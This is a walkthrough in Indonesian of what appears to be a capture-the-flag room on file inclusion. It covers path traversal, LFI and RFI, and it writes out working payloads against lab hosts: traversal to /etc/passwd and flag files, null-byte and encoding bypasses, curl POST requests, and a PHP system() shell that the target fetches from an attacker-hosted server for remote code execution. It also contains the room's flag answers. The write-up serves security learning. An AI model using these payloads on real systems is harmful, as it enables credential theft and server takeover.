# 1. Introduction

File Inclusion adalah kerentanan di mana aplikasi web mengizinkan pengguna untuk memanggil file tertentu (seperti gambar atau teks) melalui sebuah parameter di URL (contoh: ?file=CV.pdf). Masalah muncul ketika penyerang memanipulasi parameter tersebut untuk mengakses file rahasia yang seharusnya tidak boleh dilihat. Celah ini biasanya ditemukan pada bahasa pemrograman seperti PHP yang kodenya ditulis dengan buruk. Bahayanya sangat besar; penyerang bisa membocorkan data sensitif seperti kode sumber (source code), kredensial login, atau file penting sistem operasi. Bahkan, jika digabungkan dengan teknik lain, penyerang bisa melakukan Remote Command Execution (RCE) untuk mengambil alih kendali penuh atas server.

## Questions

### What does IDOR stand for?

* Insecure Direct Object Reference

---

# 3. Path Traversal

Path Traversal/Directory Transversal adalah celah keamanan yang memungkinkan penyerang membaca file di sistem. Eksploitasi ini dilakukan dengan memanipulasi URL untuk mengakses direktori sensitif.

Cara Kerja: Teknik Dot-Dot-Slash (../) [
Contoh: Jika aplikasi mencari file di /var/www/app/CVs/, penyerang bisa mengirimkan ../../../../etc/passwd untuk naik terus hingga ke akar sistem (/) lalu masuk ke folder /etc/ untuk mencuri daftar pengguna. Bisa dilakukan sekalian banyak untuk memastikan sampai ke akar dan jika kalau kelebihan tidak masalah karena tidak dianggap.

List penting
- /etc/passwd
- /etc/shadow
- /root/.bash_history
- C:\windows\win.ini

## Questions

### What function causes path traversal vulnerabilities in PHP?

* file_get_contents

---

# 4. Local File Inclusion - LFI

LFI adalah kerentanan di mana penyerang dapat memaksa aplikasi web untuk memuat (include) file yang ada di dalam server lokal. Di PHP, hal ini biasanya terjadi karena penggunaan fungsi seperti include(), require(), include_once(), atau require_once() yang parameternya bisa dikontrol oleh pengguna.

Skenario 1: Tanpa Path yang Ditentukan
- Jika kode PHP hanya berisi include($_GET["lang"]);, server akan mencari file apa pun yang kita ketikkan pada parameter lang.
- Cara Serang: Kita bisa langsung memanggil file sistem tanpa teknik tambahan.
- Contoh: http://webapp.thm/index.php?lang=/etc/passwd

Skenario 2: Dengan Path yang Ditentukan (Directory Traversal)
- Developer biasanya membatasi folder, misalnya: include("languages/" . $_GET['lang']);. Ini artinya server mencari di dalam folder languages/.
- Cara Serang: Kita harus menggunakan teknik Path Traversal (../) untuk keluar dari folder languages/ menuju akar sistem.
- Contoh: http://webapp.thm/index.php?lang=../../../../etc/passwd

## Questions

### Give Lab #1 a try to read /etc/passwd. What would the request URI be?

Kita coba dulu tulis welcome.php agar tahu bagaimana web bekerja.

[![Screenshot-from-2026-04-09-22-06-39.png](/writeup-images/50wxyLzW-Screenshot-from-2026-04-09-22-06-39.png)](/writeup-images/50wxyLzW-Screenshot-from-2026-04-09-22-06-39.png)

Web bekerja dengan /lab1.php?file=welcome.php, berarti untuk akses /etc/passwd kita bisa mengubahnya ke /lab1.php?file=/etc/passwd

[![Screenshot-from-2026-04-09-22-10-34.png](/writeup-images/2SQdmXcy-Screenshot-from-2026-04-09-22-10-34.png)](/writeup-images/2SQdmXcy-Screenshot-from-2026-04-09-22-10-34.png)

* /lab1.php?file=/etc/passwd

### In Lab #2, what is the directory specified in the include function?

[![Screenshot-from-2026-04-09-22-41-07.png](/writeup-images/VkkMQLC5-Screenshot-from-2026-04-09-22-41-07.png)](/writeup-images/VkkMQLC5-Screenshot-from-2026-04-09-22-41-07.png)

Dari sini sudah jelas di pesan error bahwa jawabannya adalah includes/

* includes

---

# 4. Local File Inclusion - LFI Continued

Terbukti tadi ketika melakukan Black Box Testing, pesan error adalah kunci untuk memahami cara kerja server. Berikut adalah beberapa skenario filter dan cara melewatinya:

Skenario 3: Bypass Ekstensi File (.php)
Beberapa developer memaksa setiap input diakhiri dengan .php (misal: include("file.php")).
- Teknik: Null Byte (%00).
- Logika: Karakter %00 memberitahu sistem untuk berhenti membaca string di titik tersebut dan mengabaikan apa pun setelahnya (termasuk tambahan .php).
- Catatan: Teknik ini hanya bekerja pada PHP versi lama (5.3.4 ke bawah).

## Questions

### Give Lab #3 a try to read /etc/passwd. What is the request look like?

Masih coba payload lama

[![Screenshot-from-2026-04-09-23-34-42.png](/writeup-images/65z3JknM-Screenshot-from-2026-04-09-23-34-42.png)](/writeup-images/65z3JknM-Screenshot-from-2026-04-09-23-34-42.png)

* /lab3.php?file=../../../../etc/passwd

Skenario 4: Bypass Filter Kata Kunci
- Jika file seperti /etc/passwd dilarang, kita bisa mengecoh sistem navigasi direktori.
- Teknik: Current Directory Trick (/.).
- Logika: Menambahkan /. di akhir path (contoh: /etc/passwd/.) secara teknis tetap merujuk pada file yang sama di sistem Linux, namun sering kali berhasil melewati filter kata kunci sederhana. Karena kalau cd .. mundur, kalau hanya cd . tidak.

[![Screenshot-from-2026-04-09-23-39-57.png](/writeup-images/bJvgLcxs-Screenshot-from-2026-04-09-23-39-57.png)](/writeup-images/bJvgLcxs-Screenshot-from-2026-04-09-23-39-57.png)

[![Screenshot-from-2026-04-09-23-40-17.png](/writeup-images/2ysxz1Pc-Screenshot-from-2026-04-09-23-40-17.png)](/writeup-images/2ysxz1Pc-Screenshot-from-2026-04-09-23-40-17.png)

## Questions

### Which function is causing the directory traversal in Lab #4?

* file_get_contents

Skenario 5: Bypass Rekursif (Pembersihan ../)
- Beberapa aplikasi menghapus string ../ secara otomatis untuk mencegah traversal.
- Teknik: Double-Wedge Traversal (....//).
- Logika: Jika aplikasi menghapus ../ satu kali, maka string ....// akan berubah menjadi ../ setelah difilter. Sisa karakter tersebut tetap membentuk perintah navigasi yang valid.

[![Screenshot-from-2026-04-09-23-43-04.png](/writeup-images/76pBLtzW-Screenshot-from-2026-04-09-23-43-04.png)](/writeup-images/76pBLtzW-Screenshot-from-2026-04-09-23-43-04.png)

Skenario 6: Bypass Direktori yang Diwajibkan
- Jika aplikasi mewajibkan input dimulai dengan folder tertentu (misal: languages/), jangan mencoba menghapusnya.
- Teknik: Sertakan folder tersebut, lalu gunakan ../.
- Payload: ?lang=languages/../../../../etc/passwd
- Logika: Kita memenuhi syarat sistem (menggunakan folder languages/), lalu segera melompat keluar dari folder tersebut menggunakan traversal.

## Questions

### Try out Lab #6 and check what is the directory that has to be in the input field?

[![Screenshot-from-2026-04-09-23-47-55.png](/writeup-images/yx1D0sc5-Screenshot-from-2026-04-09-23-47-55.png)](/writeup-images/yx1D0sc5-Screenshot-from-2026-04-09-23-47-55.png)

* THM-profile

### Try out Lab #6 and read /etc/os-release. What is the VERSION_ID value?

* 12.04

---

# 6. Remote File Inclusion - RFI

RFI adalah teknik eksploitasi di mana penyerang memasukkan file yang di-host di server luar (milik penyerang) ke dalam aplikasi web yang rentan. Berbeda dengan LFI yang mengakses file lokal, RFI menarik file eksternal melalui protokol seperti HTTP atau FTP.

Syarat dan Risiko RFI
- Syarat Utama: Di konfigurasi PHP, opsi allow_url_fopen dan allow_url_include harus dalam kondisi On.
- Risiko Tertinggi: RFI jauh lebih berbahaya daripada LFI karena penyerang bisa langsung mencapai Remote Command Execution (RCE) dengan mengirimkan script web shell dari server mereka sendiri.
- Dampak Lain: Pencurian informasi sensitif, Cross-site Scripting (XSS), dan Denial of Service (DoS).

Langkah-langkah Serangan RFI
- Host File Berbahaya: Penyerang menyimpan file teks/PHP di server mereka, misal: http://attacker.com/shell.txt.
- Injeksi URL: Penyerang memasukkan URL file tersebut ke parameter yang rentan: ?lang=http://attacker.com/shell.txt.
- Eksekusi: Server korban akan mengambil (fetch) file dari server penyerang dan mengeksekusi isinya seolah-olah itu adalah kode miliknya sendiri.

[![Screenshot-from-2026-04-10-00-42-37.png](/writeup-images/bY24kk3H-Screenshot-from-2026-04-10-00-42-37.png)](/writeup-images/bY24kk3H-Screenshot-from-2026-04-10-00-42-37.png)

---

# 8. Challanges

Langkah-langkah Pengujian LFI:
- Cari parameter yang bisa dimanipulasi, baik melalui nilai GET, POST, COOKIE, atau HTTP Header.
- Masukkan input yang normal/seharusnya untuk melihat bagaimana perilaku standar server web tersebut.
- Coba masukkan input yang tidak valid, termasuk karakter spesial (seperti ../) dan nama-nama file umum (seperti /etc/passwd).
- Jangan selalu percaya bahwa apa yang kamu ketik di formulir input akan terkirim apa adanya. Gunakan address bar browser atau alat seperti Burp Suite untuk kontrol yang lebih presisi.
- Cari pesan error saat memasukkan input tidak valid untuk mengetahui jalur direktori (path) aplikasi saat ini; jika tidak ada error, maka metode trial and error (coba-coba) adalah pilihan terbaik.
- Analisis bagaimana aplikasi memvalidasi input dan apakah ada filter keamanan tertentu yang diterapkan.
- Coba masukkan injeksi yang valid untuk membaca file-file sensitif di dalam sistem.

## Questions

### Capture Flag1 at /etc/flag1

[![Screenshot-from-2026-04-10-01-01-51.png](/writeup-images/85scttjh-Screenshot-from-2026-04-10-01-01-51.png)](/writeup-images/85scttjh-Screenshot-from-2026-04-10-01-01-51.png)

Kucoba pakai Curl untuk mengirim POST request secara manual ke server karena kalau pakai input browser pasti pakai GET dan itu tidak bisa. Metode ini memungkinkan saya memasukkan parameter file langsung ke dalam request body, sehingga batasan pada tampilan antarmuka (UI) dapat dilewati dan flag berhasil didapatkan.

Aku pakai curl -X POST -d "file=../../../../etc/flag1" http://10.49.134.153/challenges/chall1.php di terminal dan dapat flagnya. Ini bisa terjadi karena kalau curl biasa menggunakan GET jadi harus diganti ke -X POST, lalu kita mengirimkan perintah agar server membaca file yang ada di dalam sistemnya sendiri dan muncul di terminal karena server diberi perintah untuk membacanya.

[![Screenshot-from-2026-04-10-01-10-56.png](/writeup-images/NMNCm8n2-Screenshot-from-2026-04-10-01-10-56.png)](/writeup-images/NMNCm8n2-Screenshot-from-2026-04-10-01-10-56.png)

* F1x3d-iNpu7-f0rrn

### Capture Flag2 at /etc/flag2

[![Screenshot-from-2026-04-10-01-42-48.png](/writeup-images/4dL50fs7-Screenshot-from-2026-04-10-01-42-48.png)](/writeup-images/4dL50fs7-Screenshot-from-2026-04-10-01-42-48.png)

Dari sini kita paham bahwa chall ini memfokuskan pada bypass melalui cookie.

[![Screenshot-from-2026-04-10-01-12-51.png](/writeup-images/N0yfXbF7-Screenshot-from-2026-04-10-01-12-51.png)](/writeup-images/N0yfXbF7-Screenshot-from-2026-04-10-01-12-51.png)

Tebakan awal adalah codingannya adalah include("includes/" . $_COOKIE['THM'] . ".php");

Jadi yang namanya Admin tinggal kita ganti dengan pathnya dan ditambahkan metode Null Byte agar .php nya ke bypass.

[![Screenshot-from-2026-04-10-01-50-51.png](/writeup-images/fTJwpBjL-Screenshot-from-2026-04-10-01-50-51.png)](/writeup-images/fTJwpBjL-Screenshot-from-2026-04-10-01-50-51.png)

* c00k13_i5_yuMmy1

### Capture Flag3 at /etc/flag3

[![Screenshot-from-2026-04-10-20-14-21.png](/writeup-images/rpd5bWyC-Screenshot-from-2026-04-10-20-14-21.png)](/writeup-images/rpd5bWyC-Screenshot-from-2026-04-10-20-14-21.png)

Kita coba dulu simple welcome.php. Dari hasilnya menunjukkan bahwa web sanitasi titik. ../../../../etc/flag3 akan menjadi ..\/..\/..\/..\/etc\/flag3 atau semua titik hilang.
Mari mencoba solusi null bytes, double strings, dan url encoding dengan payload %252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fflag3%00


[![Screenshot-from-2026-04-10-20-29-49.png](/writeup-images/ht075sqg-Screenshot-from-2026-04-10-20-29-49.png)](/writeup-images/ht075sqg-Screenshot-from-2026-04-10-20-29-49.png)

Menarik, server sangat agresif mendecode payload dan menghapus titik dan slash serta karakter non-alfanumerik.

Mari mencoba buka hints untuk soal ini. Hintsnya adalah:
[Hint#1] Not everything is filtered! [Hint #2] The website uses $_REQUESTS to accept HTTP requests. Do research to understand it and what it accepts!

- "Not everything is filtered!": Artinya, filter "hapus semua simbol" yang kamu alami tadi sebenarnya hanya aktif di satu jalur saja (kemungkinan besar jalur GET atau URL).
- $_REQUEST: Ini adalah variabel superglobal di PHP. Dia bisa menerima data dari GET (URL), POST (Body), dan COOKIE sekaligus.

Solusinya: "Parameter Pollution" (POST)

curl -X POST -d "file=../../../../etc/flag3%00" http://10.48.144.13/challenges/chall3.php?file=welcome.php

?file=welcome.php akan terkesan aman, tapi payload akan berasda di body (-d "file=...")

Terminal akan error
Warning: Binary output can mess up your terminal. Use "--output -" to tell 
Warning: curl to output it to your terminal anyway, or consider "--output 
Warning: <FILE>" to save to a file.

Jadi fix payload adalah : curl -X POST -d "file=../../../../etc/flag3%00" "http://10.48.144.13/challenges/chall3.php?file=welcome.php" --output -

[![Screenshot-from-2026-04-10-21-54-10.png](/writeup-images/y87BY4Ds-Screenshot-from-2026-04-10-21-54-10.png)](/writeup-images/y87BY4Ds-Screenshot-from-2026-04-10-21-54-10.png)

* P0st_1s_w0rk1in9

### Gain RCE in Lab #Playground /playground.php with RFI to execute the hostname command. What is the output?

Buat payload dulu : <?php system('hostname'); ?> di file txt (misal shell.txt)

Lalu kita host di server python dengan : sudo python3 -m http.server 8080

Kita run agar payload di komputer kita di GET oleh website tersebut http://10.48.144.13/challenges/chall3.php?file=http://ip-komputer:8080/shell.txt

[![Screenshot-from-2026-04-10-23-11-54.png](/writeup-images/c1YWNMsC-Screenshot-from-2026-04-10-23-11-54.png)](/writeup-images/c1YWNMsC-Screenshot-from-2026-04-10-23-11-54.png)

* lfi-vm-thm-f8c5b1a78692